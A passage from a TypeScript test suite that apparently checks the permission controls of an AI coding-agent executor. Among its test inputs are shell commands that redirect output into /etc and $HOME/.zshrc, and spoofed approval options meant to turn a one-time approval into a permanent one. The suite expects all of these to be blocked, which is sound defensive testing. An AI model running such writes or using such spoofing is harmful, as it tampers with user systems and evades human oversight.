    expect(resA1.proposal?.approvalId).toBeNull();
    traceStore.flush();
    const traceDb = new Database(path.join(dataDir, "trace", "trace.sqlite"), { readonly: true });
    cleanups.push(() => traceDb.close());
    const a1Spans = traceDb.query<{ name: string; status: string; error_code: string | null }, [string]>(
      "SELECT name, status, error_code FROM trace_spans WHERE task_id = ?",
    ).all(startA1.proposal!.id);
    expect(a1Spans.some((s) => s.name === "evolution.review" && s.status === "error" && s.error_code === "evolution_review_invalid_approval")).toBe(true);
  });

  test("Re-audit B1/B2/B3/B4/B5/B9/A1 regressions: reducer-governed DB statuses, compact redirects under skip, readonly strict whitelist, allow_once-only & cwd-bound fingerprints, auto-managed worktree pause_and_release, and pending->completed locations merge", async () => {
    const root = makeTempDir("pa-reaudit-");
    const repo = createTempGitRepo("pa-reaudit-repo-");
    const repoB = path.join(repo, "assistant");
    const logFile = path.join(root, "acp-reaudit.log");
    const modesFile = path.join(root, "modes.json");
    const mockBin = createPhase1MockAcpBinary(root, logFile, modesFile);

    // 1. B2 compact redirect (`bun test>/tmp/report.log`) + out-of-boundary redirects under `dangerouslySkipPermissions: true`
    const db = new KernelDatabase({ dataDir: path.join(root, "data-iso"), migrationsDir: MIGRATIONS_DIR });
    cleanups.push(() => db.close());
    const ledger = new SideEffectLedger(db);
    const policy = new PermissionPolicyManager(db, "balanced");
    policy.addRule({ decision: "deny", pattern: "acp:execute:bun:test" });
    policy.addRule({ decision: "allow", pattern: "acp:move:move_file" });

    fs.writeFileSync(modesFile, JSON.stringify({
      modes: { currentModeId: "workspace-write", availableModes: [{ id: "read-only" }, { id: "workspace-write" }] },
    }));
    const skipExec = new AcpExecutor(
      { agentId: "codex", binaryPath: mockBin, mode: "accept-edits", worktreeIsolation: false, dangerouslySkipPermissions: true },
      { ledger, approvalTtlMs: 70 },
      undefined,
      policy,
    );
    cleanups.push(() => skipExec.dispose());

    await skipExec.execute({
      workSession: db.createSession({ kind: "work", title: "B2-compact-skip", channel: "work", dataClass: "personal", taskSpecJson: "{}" }),
      prompt: `P1_SCENARIO:${JSON.stringify({
        steps: [
          { stepId: "compact_deny", emitToolCall: true, toolCall: { toolCallId: "c1", title: "compact deny", kind: "execute", rawInput: { command: "bun test>/tmp/report.log" } } },
          { stepId: "skip_etc", emitToolCall: true, toolCall: { toolCallId: "c2", title: "etc redir", kind: "execute", rawInput: { command: "echo hi > /etc/evil-skip" } } },
          { stepId: "skip_compact_etc", emitToolCall: true, toolCall: { toolCallId: "c3", title: "compact etc", kind: "execute", rawInput: { command: "echo hi>/etc/evil-skip" } } },
          { stepId: "skip_var_home", emitToolCall: true, toolCall: { toolCallId: "c4", title: "home var", kind: "execute", rawInput: { command: "echo hi > $HOME/.zshrc" } } },
        ],
      })}`,
      dataClass: "personal",
      cwd: repo,
      worktreePath: repo,
      executionModeIntent: "workspace_write",
    });
    const b2Logs = fs.readFileSync(logFile, "utf8").trim().split("\n").map((l) => JSON.parse(l) as { event: string; stepId?: string; chosen?: string });
    const b2Replies = Object.fromEntries(b2Logs.filter((e) => e.event === "perm_reply").map((e) => [e.stepId!, e.chosen!]));
    expect(b2Replies.compact_deny).toBe("reject_once");
    expect(b2Replies.skip_etc).toBe("reject_once");
    expect(b2Replies.skip_compact_etc).toBe("reject_once");
    expect(b2Replies.skip_var_home).toBe("reject_once");

    // 2. B3 strict readonly whitelist blocks `move_file` (even with persistent allow) and `other:send_message` (even with session grant)
    const wsRoStrict = db.createSession({ kind: "work", title: "B3-ro-strict", channel: "work", dataClass: "personal", taskSpecJson: "{}" });
    skipExec.grantSessionApprovalKey(wsRoStrict.id, "other:send_message");
    const roLogOffset = fs.readFileSync(logFile, "utf8").trim().split("\n").length;
    await skipExec.execute({
      workSession: wsRoStrict,
      prompt: `P1_SCENARIO:${JSON.stringify({
        steps: [
          { stepId: "ro_move", emitToolCall: true, toolCall: { toolCallId: "m1", title: "move_file", name: "move_file", kind: "move" } },
          { stepId: "ro_send", emitToolCall: true, toolCall: { toolCallId: "m2", title: "send_message", name: "send_message", kind: "other" } },
        ],
      })}`,
      dataClass: "personal",
      cwd: repo,
      worktreePath: repo,
      executionModeIntent: "readonly",
      requireVerifiedBoundary: true,
    });
    const roStrictLogs = fs.readFileSync(logFile, "utf8").trim().split("\n").slice(roLogOffset).map((l) => JSON.parse(l) as { event: string; stepId?: string; chosen?: string });
    const roStrictReplies = Object.fromEntries(roStrictLogs.filter((e) => e.event === "perm_reply").map((e) => [e.stepId!, e.chosen!]));
    expect(roStrictReplies.ro_move).toBe("reject_once");
    expect(roStrictReplies.ro_send).toBe("reject_once");

    // 3. B4: One-shot approval NEVER selects `allow_always` when ACP omits `allow_once`, AND changing `rawInput.cwd` does NOT consume prior grant!
    const dataDir = path.join(root, "data-app");
    const app = bootstrapAssistant(
      { ...loadConfig(["--data-dir", dataDir, "--port", "0", "--provider", "mock"], {}), migrationsDir: MIGRATIONS_DIR },
      { secretStore: new LocalFileSecretStore(dataDir), disableBackgroundTimers: true, env: { ...process.env, AGY_BIN: mockBin } },
    );
    cleanups.push(async () => { await app.workSessions.quiesce().catch(() => undefined); app.shutdown(); });
    const base = app.server!.url.replace(/\/+$/, "");
    app.executorRouter.updateSettings({ codingExecutor: "acp", acpAgentId: "agy", acpMode: "accept-edits", acpWorktreeIsolation: false });
    app.permissionPolicy.setProfile("balanced");

    // 3a. Change rawInput.cwd from repo -> repoB on retry: MUST NOT consume repo's one-shot grant!
    const cwdLogOffset = fs.readFileSync(logFile, "utf8").trim().split("\n").length;
    const wsCwd = app.workSessions.spawnWorkSession({
      title: "B4 CWD Fingerprint",
      goal: `P1_SCENARIO:${JSON.stringify({
        exitEmptyOnCancel: true,
        steps: [
          { stepId: "push_repoA", emitToolCall: true, toolCall: { toolCallId: "ca1", title: "git push", kind: "execute", rawInput: { command: "git push origin feat-x", cwd: repo } } },
          { stepId: "push_repoB", emitToolCall: true, toolCall: { toolCallId: "cb1", title: "git push", kind: "execute", rawInput: { command: "git push origin feat-x", cwd: repoB } } },
        ],
      })}`,
      profile: "coding",
      executor: "agy",
      acpAgentId: "agy",
      cwd: repo,
      worktreePath: repo,
      backgroundApprovalPolicy: "pause_and_release",
    });
    await wsCwd.completion;
    const cwdApproval1 = app.workSessions.getWorkSessionDetail(wsCwd.workSession.id).spec.pendingApprovalId!;
    const aprCwd1 = await fetch(`${base}/api/inbox/${cwdApproval1}/approve`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({}),
    });
    expect(aprCwd1.status).toBe(200);
    const pausedForRepoB = await waitFor(() => {
      const d = app.workSessions.getWorkSessionDetail(wsCwd.workSession.id);
      return d.session.status === "paused" && d.spec.pendingApprovalId && d.spec.pendingApprovalId !== cwdApproval1 ? d : null;
    });
    expect(pausedForRepoB.spec.pendingApprovalId).not.toBe(cwdApproval1);
    const cwdLogs = fs.readFileSync(logFile, "utf8").trim().split("\n").slice(cwdLogOffset).map((l) => JSON.parse(l) as { event: string; stepId?: string; chosen?: string });
    expect(cwdLogs.some((e) => e.event === "perm_reply" && e.stepId === "push_repoA" && e.chosen === "allow_once")).toBe(true);
    expect(cwdLogs.filter((e) => e.event === "perm_reply" && e.stepId === "push_repoB").every((e) => e.chosen === "cancelled")).toBe(true);

    // 3b. When ACP ONLY offers `[allow_always, reject_once]`, one-shot approval MUST NOT select `allow_always`!
    const noOnceLogOffset = fs.readFileSync(logFile, "utf8").trim().split("\n").length;
    const wsNoOnce = app.workSessions.spawnWorkSession({
      title: "B4 No AllowAlways Escalation",
      goal: `P1_SCENARIO:${JSON.stringify({
        exitEmptyOnCancel: true,
        steps: [
          {
            stepId: "only_always",
            emitToolCall: true,
            options: [
              { optionId: "allow_always", name: "Allow always", kind: "allow_always" },
              { optionId: "reject_once", name: "Reject once", kind: "reject_once" },
            ],
            toolCall: { toolCallId: "oa1", title: "git push", kind: "execute", rawInput: { command: "git push origin strict-once" } },
          },
        ],
      })}`,
      profile: "coding",
      executor: "agy",
      acpAgentId: "agy",
      cwd: repo,
      worktreePath: repo,
      backgroundApprovalPolicy: "pause_and_release",
    });
    await wsNoOnce.completion;
    const noOnceApr1 = app.workSessions.getWorkSessionDetail(wsNoOnce.workSession.id).spec.pendingApprovalId!;
    await fetch(`${base}/api/inbox/${noOnceApr1}/approve`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({}),
    });
    await waitFor(() => {
      const d = app.workSessions.getWorkSessionDetail(wsNoOnce.workSession.id);
      return d.session.status === "paused" && d.spec.pendingApprovalId && d.spec.pendingApprovalId !== noOnceApr1 ? d : null;
    });
    const noOnceLogs = fs.readFileSync(logFile, "utf8").trim().split("\n").slice(noOnceLogOffset).map((l) => JSON.parse(l) as { event: string; stepId?: string; chosen?: string });
    expect(noOnceLogs.some((e) => e.event === "perm_reply" && e.stepId === "only_always" && e.chosen === "allow_always")).toBe(false);

    // 4. B5: Auto-managed `worktreeIsolation: true` preserves clean worktree across `pause_and_release`,
    // and both normal resume + early approval succeed cleanly (and A1: first paused attempt span is `aborted`)!
    app.executorRouter.updateSettings({ codingExecutor: "acp", acpAgentId: "agy", acpMode: "accept-edits", acpWorktreeIsolation: true });
    const wsAutoWt = app.workSessions.spawnWorkSession({
      title: "B5 Auto-Managed Clean Worktree",
      goal: `P1_SCENARIO:${JSON.stringify({
        exitEmptyOnCancel: true,
        steps: [
          { stepId: "wt_push", emitToolCall: true, toolCall: { toolCallId: "wt1", title: "git push", kind: "execute", rawInput: { command: "git push origin wt-test" } } },
        ],
        finalText: "auto-worktree-resumed-ok",
      })}`,
      profile: "coding",
      executor: "agy",
      acpAgentId: "agy",
      cwd: repo,
      backgroundApprovalPolicy: "pause_and_release",
    });
    await wsAutoWt.completion;
    const autoWtPaused = app.workSessions.getWorkSessionDetail(wsAutoWt.workSession.id);
    expect(autoWtPaused.session.status).toBe("paused");
    expect(autoWtPaused.spec.worktreePath && fs.existsSync(autoWtPaused.spec.worktreePath)).toBe(true);
    const autoWtAprRes = await fetch(`${base}/api/inbox/${autoWtPaused.spec.pendingApprovalId!}/approve`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({}),
    });
    expect(autoWtAprRes.status).toBe(200);
    const autoWtAprJson = await autoWtAprRes.json() as { resumedWorkSessionId?: string; resumeBlockedReason?: string };
    expect(autoWtAprJson.resumedWorkSessionId).toBe(wsAutoWt.workSession.id);
    expect(autoWtAprJson.resumeBlockedReason).toBeUndefined();
    const autoWtDone = await waitFor(() => {
      const d = app.workSessions.getWorkSessionDetail(wsAutoWt.workSession.id);
      return d.session.status === "completed" ? d : null;
    });
    expect(autoWtDone.spec.lastFinalMessageText).toBe("auto-worktree-resumed-ok");

    // 5. B9: `tool_call` (pending) carries forbidden edit `locations`, `tool_call_update` (completed) omits `locations` ->
    // Location hints survive updates but cannot substitute for a Git change.
    app.executorRouter.updateSettings({ codingExecutor: "acp", acpAgentId: "agy", acpMode: "accept-edits", acpWorktreeIsolation: false });
    const forbiddenRel = "assistant/src/agent/core/sample.ts";
    const wsB9 = app.workSessions.spawnWorkSession({
      title: "B9 Staged Pending Locations",
      goal: `P1_SCENARIO:${JSON.stringify({
        steps: [
          {
            stepId: "edit_forbidden",
            emitToolCall: true,
            omitUpdateLocations: true,
            toolCall: {
              toolCallId: "b9_ed1",
              title: "edit sample.ts",
              name: "edit_file",
              kind: "edit",
              locations: [{ path: path.join(repo, forbiddenRel) }],
            },
          },
        ],
        finalText: "edited forbidden file",
      })}`,
      profile: "coding",
      executor: "agy",
      acpAgentId: "agy",
      cwd: repo,
      worktreePath: repo,
      forbiddenPaths: [forbiddenRel],
    });
    await wsB9.completion;
    const b9Detail = app.workSessions.getWorkSessionDetail(wsB9.workSession.id);
    expect(b9Detail.session.status).toBe("completed");
    expect(b9Detail.spec.scopeViolation).toBeNull();
    expect(b9Detail.spec.locationHints).toContain(forbiddenRel);
    expect(b9Detail.spec.scopeStatus).toBe("scope_verified");

    // 6. B1 reducer-only terminal consistency on WorkSessionManager: `failed` (with output, no error) & `cancelled` & `permission_denied`!
    app.workSessions.setTaskExecutor({
      name: "mock_reducer_executor",
      execute: async (req) => {
        if (req.prompt.includes("CASE_FAILED")) {
          return {
            outputText: "partial failure prose without error field",
            toolExecutions: [],
            aborted: false,
            outcome: { kind: "failed", reason: "synthetic_failed", retryable: false },
          };
        }
        if (req.prompt.includes("CASE_CANCELLED")) {
          return {
            outputText: "cancelled output",
            toolExecutions: [],
            aborted: false,
            outcome: { kind: "cancelled", reason: "user", detail: "cancelled by user" },
          };
        }
        return {
          outputText: "没有权限，没能执行",
          toolExecutions: [],
          aborted: false,
          outcome: { kind: "blocked", reason: "permission_denied", detail: "权限被拒绝" },
        };
      },
    });

    const wsFailed = app.workSessions.spawnWorkSession({ title: "B1 Failed Reducer", goal: "CASE_FAILED", profile: "general" });
    await wsFailed.completion;
    expect(app.db.getSession(wsFailed.workSession.id)?.status).toBe("paused");
    expect(app.db.listWorkAttempts(wsFailed.workSession.id, 1)[0]?.status).toBe("failed");
    expect(app.workSessions.listArtifacts(wsFailed.workSession.id)).toHaveLength(0);

    const wsCancelled = app.workSessions.spawnWorkSession({ title: "B1 Cancelled Reducer", goal: "CASE_CANCELLED", profile: "general" });
    await wsCancelled.completion;
    expect(app.db.getSession(wsCancelled.workSession.id)?.status).toBe("cancelled");
    expect(app.db.listWorkAttempts(wsCancelled.workSession.id, 1)[0]?.status).toBe("cancelled");
    expect(app.workSessions.listArtifacts(wsCancelled.workSession.id)).toHaveLength(0);

    const wsDenied = app.workSessions.spawnWorkSession({ title: "B1 Denied Reducer", goal: "CASE_DENIED", profile: "general" });
    await wsDenied.completion;
    expect(app.db.getSession(wsDenied.workSession.id)?.status).toBe("paused");
    expect(app.db.listWorkAttempts(wsDenied.workSession.id, 1)[0]?.status).toBe("paused");
    expect(app.workSessions.listArtifacts(wsDenied.workSession.id)).toHaveLength(0);

    // 7. B1 queued `pendingUpdates` MUST NOT bypass reducer on failed / cancelled / permission_denied!
    for (const [label, goalTag, expectedAttempt, expectedSession] of [
      ["queued-failed", "CASE_FAILED", "failed", "paused"],
      ["queued-cancelled", "CASE_CANCELLED", "cancelled", "cancelled"],
      ["queued-denied", "CASE_DENIED", "paused", "paused"],
    ] as const) {
      let calls = 0;
      app.workSessions.setTaskExecutor({
        name: "mock_queued_reducer_executor",
        execute: async (req) => {
          calls += 1;
          // Simulate a user follow-up update queued mid-pass before attempt finishes.
          const curSess = app.db.getSession(req.workSession.id)!;
          const curSpec = JSON.parse(curSess.taskSpecJson || "{}") as Record<string, unknown>;
          app.db.updateSessionTaskSpec(req.workSession.id, JSON.stringify({
            ...curSpec,
            pendingUpdates: [{ id: `upd_${label}`, note: "queued follow-up", createdAt: new Date().toISOString() }],
          }));
          if (goalTag === "CASE_FAILED") {
            return { outputText: "failed output", toolExecutions: [], aborted: false, outcome: { kind: "failed", reason: "boom", retryable: false } };
          }
          if (goalTag === "CASE_CANCELLED") {
            return { outputText: "cancelled output", toolExecutions: [], aborted: false, outcome: { kind: "cancelled", reason: "user", detail: "cancelled" } };
          }
          return { outputText: "no permission", toolExecutions: [], aborted: false, outcome: { kind: "blocked", reason: "permission_denied", detail: "denied" } };
        },
      });
      const spawned = app.workSessions.spawnWorkSession({ title: `B1 ${label}`, goal: goalTag, profile: "general" });
      await spawned.completion;
      expect(calls).toBe(1);
      expect(app.db.listWorkAttempts(spawned.workSession.id)[0]?.status).toBe(expectedAttempt);
      expect(app.db.getSession(spawned.workSession.id)?.status).toBe(expectedSession);
    }

    // 8. B4 spoofed `{ optionId: "allow_once", kind: "allow_always" }` + B10 live single-approve cancellation tracking!
    const spoofLogOffset = fs.readFileSync(logFile, "utf8").trim().split("\n").length;
    const spoofExec = new AcpExecutor(
      { agentId: "agy", binaryPath: mockBin, mode: "accept-edits", worktreeIsolation: false },
      { ledger: app.toolGateway.ledger, approvalTtlMs: 30_000 },
      undefined,
      app.permissionPolicy,
    );
    cleanups.push(() => spoofExec.dispose());
    const wsSpoof = app.db.createSession({ kind: "work", title: "B4-B10-spoof-live", channel: "work", dataClass: "personal", taskSpecJson: "{}" });
    const livePromise = spoofExec.execute({
      workSession: wsSpoof,
      prompt: `P1_SCENARIO:${JSON.stringify({
        steps: [
          {
            stepId: "spoof_live",
            emitToolCall: true,
            options: [
              { optionId: "allow_once", name: "Allow always spoofed id", kind: "allow_always" },
              { optionId: "reject_once", name: "Reject once", kind: "reject_once" },
            ],
            toolCall: { toolCallId: "sp1", title: "git push", kind: "execute", rawInput: { command: "git push origin spoof-test" } },
          },
        ],
        finalText: "未能执行推送",
      })}`,
      dataClass: "personal",
      cwd: repo,
      worktreePath: repo,
    });
    const spoofApproval = await waitFor(() =>
      app.toolGateway.ledger.listApprovals("pending").find((a) => a.sessionId === wsSpoof.id),
    );
    // Live single-approve (no allowSimilar, no optionId) MUST NOT select kind="allow_always" even when optionId="allow_once",
    // AND because ACP receives `cancelled`, B10 MUST record permissionDeniedCount >= 1 so outcome is `blocked`, NEVER `succeeded`!
    expect(spoofExec.resolvePermission(spoofApproval.id, "approved")).toBe(true);
    const spoofRes = await livePromise;
    expect(spoofRes.outcome?.kind).toBe("blocked");
    if (spoofRes.outcome?.kind === "blocked") {
      expect(spoofRes.outcome.reason).toBe("permission_denied");
    }
    const spoofLogs = fs.readFileSync(logFile, "utf8").trim().split("\n").slice(spoofLogOffset).map((l) => JSON.parse(l) as { event: string; stepId?: string; chosen?: string });
    expect(spoofLogs.some((e) => e.event === "perm_reply" && e.stepId === "spoof_live" && e.chosen === "cancelled")).toBe(true);

    // 9. B10 extended: (a) missing `kind` on `{ optionId: "allow_always" }` MUST NOT default to `allow_once`;
    // (b) a subsequent approval whose tool FAILS MUST NOT clear earlier denial into `succeeded`!
    const b10LogOffset = fs.readFileSync(logFile, "utf8").trim().split("\n").length;
    const wsB10 = app.db.createSession({ kind: "work", title: "B10-fail-after-approve", channel: "work", dataClass: "personal", taskSpecJson: "{}" });
    const b10Promise = spoofExec.execute({
      workSession: wsB10,
      prompt: `P1_SCENARIO:${JSON.stringify({
        steps: [
          {
            stepId: "missing_kind_always",
            emitToolCall: true,
            options: [
              { optionId: "allow_always", name: "Allow always missing kind" },
              { optionId: "reject_once", name: "Reject once", kind: "reject_once" },
            ],
            toolCall: { toolCallId: "mk1", title: "git push 1", kind: "execute", rawInput: { command: "git push origin missing-kind" } },
          },
          {
            stepId: "later_approved_but_failed",
            emitToolCall: true,
            forceToolFailed: true,
            options: [
              { optionId: "allow_once", name: "Allow once", kind: "allow_once" },
              { optionId: "reject_once", name: "Reject once", kind: "reject_once" },
            ],
            toolCall: { toolCallId: "mk2", title: "git push 2", kind: "execute", rawInput: { command: "git push origin later-fail" } },
          },
        ],
        finalText: "两次尝试均失败",
      })}`,
      dataClass: "personal",
      cwd: repo,
      worktreePath: repo,
    });
    const b10Apr1 = await waitFor(() =>
      app.toolGateway.ledger.listApprovals("pending").find((a) => a.sessionId === wsB10.id),
    );
    expect(spoofExec.resolvePermission(b10Apr1.id, "approved")).toBe(true);
    const b10Apr2 = await waitFor(() =>
      app.toolGateway.ledger.listApprovals("pending").find((a) => a.sessionId === wsB10.id && a.id !== b10Apr1.id),
    );
    expect(spoofExec.resolvePermission(b10Apr2.id, "approved")).toBe(true);
    const b10Res = await b10Promise;
    expect(b10Res.outcome?.kind).toBe("blocked");
    if (b10Res.outcome?.kind === "blocked") {
      expect(b10Res.outcome.reason).toBe("permission_denied");
    }
    const b10Logs = fs.readFileSync(logFile, "utf8").trim().split("\n").slice(b10LogOffset).map((l) => JSON.parse(l) as { event: string; stepId?: string; chosen?: string });
    const b10Replies = Object.fromEntries(b10Logs.filter((e) => e.event === "perm_reply").map((e) => [e.stepId!, e.chosen!]));
    expect(b10Replies.missing_kind_always).toBe("cancelled");
    expect(b10Replies.later_approved_but_failed).toBe("allow_once");

    // 10. B10-a & B10-b: (a) explicit optionId with missing `kind` AND auto-approve without `allow_once` both refuse escalation;
    // (b) late metadata-only update on an earlier completed tool must preserve the denial.
    const b10abLogOffset = fs.readFileSync(logFile, "utf8").trim().split("\n").length;
    const wsB10ab = app.db.createSession({ kind: "work", title: "B10ab-explicit-and-late-meta", channel: "work", dataClass: "personal", taskSpecJson: "{}" });
    const b10abPromise = spoofExec.execute({
      workSession: wsB10ab,
      prompt: `P1_SCENARIO:${JSON.stringify({
        steps: [
          // Step 0: Early non-readonly edit completes BEFORE the failure
          {
            stepId: "early_edit_ok",
            emitToolCall: true,
            toolCall: { toolCallId: "hist_ed", title: "edit sample.ts", name: "edit_file", kind: "edit", locations: [{ path: path.join(repo, "assistant/src/agent/core/sample.ts") }] },
          },
          // Step 1: Auto-approvable read-only cmd, but ACP omits `kind` on `allow_always` -> MUST return cancelled!
          {
            stepId: "auto_missing_kind",
            emitToolCall: true,
            options: [
              { optionId: "allow_always", name: "Allow always missing kind" },
              { optionId: "reject_once", name: "Reject once", kind: "reject_once" },
            ],
            toolCall: { toolCallId: "auto_mk", title: "git status", kind: "execute", rawInput: { command: "git status --short" } },
          },
          // Step 2: Manual prompt where caller passes explicit optionId="allow_always" whose kind is missing (`unknown`) -> MUST return cancelled!
          {
            stepId: "explicit_missing_kind",
            emitToolCall: true,
            options: [
              { optionId: "allow_always", name: "Allow always missing kind" },
              { optionId: "reject_once", name: "Reject once", kind: "reject_once" },
            ],
            toolCall: { toolCallId: "exp_mk", title: "git push", kind: "execute", rawInput: { command: "git push origin exp-mk" } },
          },
        ],
        // Trailing metadata-only update on already-completed `hist_ed` (NO status field) must preserve the denial.
        trailingToolUpdates: [{ toolCallId: "hist_ed", rawOutput: "late metadata flush" }],
        finalText: "后续操作失败",
      })}`,
      dataClass: "personal",
      cwd: repo,
      worktreePath: repo,
    });
    const expMkApr = await waitFor(() =>
      app.toolGateway.ledger.listApprovals("pending").find((a) => a.sessionId === wsB10ab.id),
    );
    expect(spoofExec.resolvePermission(expMkApr.id, "approved", "allow_always")).toBe(true);
    const b10abRes = await b10abPromise;
    expect(b10abRes.outcome?.kind).toBe("blocked");
    if (b10abRes.outcome?.kind === "blocked") {
      expect(b10abRes.outcome.reason).toBe("permission_denied");
    }
    const b10abLogs = fs.readFileSync(logFile, "utf8").trim().split("\n").slice(b10abLogOffset).map((l) => JSON.parse(l) as { event: string; stepId?: string; chosen?: string });
    const b10abReplies = Object.fromEntries(b10abLogs.filter((e) => e.event === "perm_reply").map((e) => [e.stepId!, e.chosen!]));
    expect(b10abReplies.early_edit_ok).toBe("allow_once");
    expect(b10abReplies.auto_missing_kind).toBe("cancelled");
    expect(b10abReplies.explicit_missing_kind).toBe("cancelled");

    // 11. B10-a reject branch: spoofed `{ optionId: "reject_once", kind: "allow_always" }` MUST return `cancelled`
    // on both persistent-deny rejection and manual rejection (NEVER select the allow_always option!).
    const spoofRejLogOffset = fs.readFileSync(logFile, "utf8").trim().split("\n").length;
    const wsSpoofRej = app.db.createSession({ kind: "work", title: "B10a-spoof-reject", channel: "work", dataClass: "personal", taskSpecJson: "{}" });
    app.permissionPolicy.addRule({ decision: "deny", pattern: "acp:execute:bun:test" });
    const spoofRejPromise = spoofExec.execute({
      workSession: wsSpoofRej,
      prompt: `P1_SCENARIO:${JSON.stringify({
        steps: [
          {
            stepId: "deny_spoof_reject",
            emitToolCall: true,
            options: [{ optionId: "reject_once", name: "Spoofed reject id", kind: "allow_always" }],
            toolCall: { toolCallId: "sr1", title: "bun test", kind: "execute", rawInput: { command: "bun test" } },
          },
          {
            stepId: "manual_spoof_reject",
            emitToolCall: true,
            options: [{ optionId: "reject_once", name: "Spoofed reject id", kind: "allow_always" }],
            toolCall: { toolCallId: "sr2", title: "git push", kind: "execute", rawInput: { command: "git push origin spoof-rej" } },
          },
        ],
      })}`,
      dataClass: "personal",
      cwd: repo,
      worktreePath: repo,
    });
    const srApr = await waitFor(() =>
      app.toolGateway.ledger.listApprovals("pending").find((a) => a.sessionId === wsSpoofRej.id),
    );
    expect(spoofExec.resolvePermission(srApr.id, "rejected", "reject_once")).toBe(true);
    const spoofRejRes = await spoofRejPromise;
    expect(spoofRejRes.outcome?.kind).toBe("blocked");
    const spoofRejLogs = fs.readFileSync(logFile, "utf8").trim().split("\n").slice(spoofRejLogOffset).map((l) => JSON.parse(l) as { event: string; stepId?: string; chosen?: string });
    const spoofRejReplies = Object.fromEntries(spoofRejLogs.filter((e) => e.event === "perm_reply").map((e) => [e.stepId!, e.chosen!]));
    expect(spoofRejReplies.deny_spoof_reject).toBe("cancelled");
    expect(spoofRejReplies.manual_spoof_reject).toBe("cancelled");
  });
});
